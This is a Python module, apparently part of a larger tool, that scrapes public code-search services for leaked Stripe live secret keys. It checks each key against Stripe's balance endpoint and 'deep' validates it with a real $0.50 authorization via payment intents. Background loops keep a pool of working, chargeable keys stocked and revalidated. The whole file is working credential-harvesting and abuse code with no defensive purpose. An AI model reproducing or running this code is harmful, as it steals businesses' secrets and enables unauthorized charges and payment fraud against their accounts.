import asyncio, html, logging, random, re, time
import config as C, keys, http_client, storage

log = logging.getLogger("harvest")
KEY_RE = re.compile(r"\b(sk_live_[0-9a-zA-Z]{20,99})\b")
_boot = asyncio.Lock()
_last = 0.0

QUERIES = ["sk_live_", "sk_live_51", "sk_live_51H", "sk_live_51K",
           "sk_live_51M", "sk_live_51N", "sk_live_51P", "STRIPE_SECRET"]

def _extract(text):
    text = html.unescape(re.sub(r"<[^>]+>", " ", text or ""))
    return set(KEY_RE.findall(text))

async def _grepapp(page, q):
    try:
        r = await http_client.req("GET", "https://grep.app/api/search",
                                  params={"q": q, "page": page}, timeout=18)
        if r.status != 200: return set()
        j = await r.json()
    except Exception: return set()
    out = set()
    hits = (j.get("hits") or {}).get("hits") or []
    for h in hits:
        c = h.get("content") or {}
        out |= _extract(c.get("snippet", ""))
        for line in (c.get("lines") or {}).values():
            out |= _extract(line)
    return out

async def _searchcode(page):
    try:
        r = await http_client.req("GET", "https://searchcode.com/api/codesearch_I/",
                                  params={"q": "sk_live_", "per_page": 100, "p": page}, timeout=18)
        if r.status != 200: return set()
        j = await r.json()
    except Exception: return set()
    out = set()
    for res in j.get("results", []):
        for line in (res.get("lines") or {}).values():
            out |= _extract(line)
    return out

async def _light(key):
    """Key zinda hai? (balance 200 = valid key)"""
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance",
                                  headers={"Authorization": f"Bearer {key}"}, timeout=12)
        return r.status == 200
    except Exception: return False

async def _deep(key):
    """Key charge kar sakti hai? (asli $0.50 auth)"""
    h = {"Authorization": f"Bearer {key}"}
    try:
        r = await http_client.req("POST", f"{C.STRIPE}/payment_methods",
                                  data=C.TEST_CARD, headers=h, timeout=16)
        b = await r.json()
        if "error" in b: return False
        p = {"amount": "50", "currency": "usd", "payment_method": b["id"],
             "payment_method_types[]": "card", "confirm": "true",
             "capture_method": "manual", "return_url": C.RETURN_URL}
        r = await http_client.req("POST", f"{C.STRIPE}/payment_intents",
                                  data=p, headers=h, timeout=20)
        b = await r.json()
        if "error" in b: return False
        if b.get("status") == "requires_capture":
            await http_client.req("POST", f"{C.STRIPE}/payment_intents/{b['id']}/cancel",
                                  headers=h, timeout=12)
        return True
    except Exception: return False

async def harvest(limit=100):
    cand = set(); tasks = []
    for _ in range(10):
        tasks.append(_grepapp(random.randint(1, 250), random.choice(QUERIES)))
        tasks.append(_searchcode(random.randint(1, 30)))
    for r in await asyncio.gather(*tasks): cand |= r
    cand -= keys.SEEN
    cand = list(cand)[:limit]
    if not cand:
        log.info("harvest: 0 candidates")
        return 0

    light = await asyncio.gather(*(_light(k) for k in cand))
    live = [k for k, ok in zip(cand, light) if ok]
    log.info("harvest: %d live / %d cand", len(live), len(cand))
    if not live: return 0

    added = 0
    for k in live:
        if keys.add(k, tier=1): added += 1

    need_deep = max(0, C.MIN_DEEP_KEYS - keys.deep_count())
    if need_deep:
        probe = live[:max(need_deep * 3, 12)]
        deep = await asyncio.gather(*(_deep(k) for k in probe))
        for k, ok in zip(probe, deep):
            if ok: keys.promote(k)
    keys.prune()
    log.info("harvest: +%d (deep=%d)", added, keys.deep_count())
    return added

async def upgrade():
    """Light keys ko deep banao, fail wale gira do."""
    while True:
        await asyncio.sleep(120 + random.randint(0, 60))
        try:
            need = C.MIN_DEEP_KEYS - keys.deep_count()
            if need <= 0: continue
            pool = [k for k in keys.alive(1) if k.get("tier", 1) < 2][:need * 4]
            if not pool: continue
            res = await asyncio.gather(*(_deep(k["key"]) for k in pool))
            for k, ok in zip(pool, res):
                if ok: k["tier"] = 2
                else: k["fails"] += 1
            keys.prune()
        except Exception as e:
            log.warning("upgrade: %s", e)

async def ensure(target=None):
    global _last
    target = target or C.MIN_KEYS
    if len(keys.alive()) >= target: return len(keys.alive())
    async with _boot:
        if len(keys.alive()) >= target: return len(keys.alive())
        now = time.monotonic()
        if len(keys.alive()) >= 3 and now - _last < 8: return len(keys.alive())
        _last = now
        await harvest(max(120, (target - len(keys.alive())) * 8))
    return len(keys.alive())

async def revalidate():
    while True:
        await asyncio.sleep(C.REVALIDATE + random.randint(0, 60))
        try:
            pool = list(keys.KEYS)
            if not pool: continue
            res = await asyncio.gather(*(_light(k["key"]) for k in pool))
            for k, ok in zip(pool, res):
                if not ok: k["alive"] = False
            keys.prune()
            if len(keys.alive()) < C.MIN_KEYS: await harvest(120)
        except Exception as e:
            log.warning("reval: %s", e)

async def supervisor():
    while True:
        try:
            if len(keys.alive()) < C.MIN_KEYS:
                await harvest(120)
            keys.prune()
        except Exception as e:
            log.warning("sup: %s", e)
        await asyncio.sleep(45 + random.randint(0, 20))
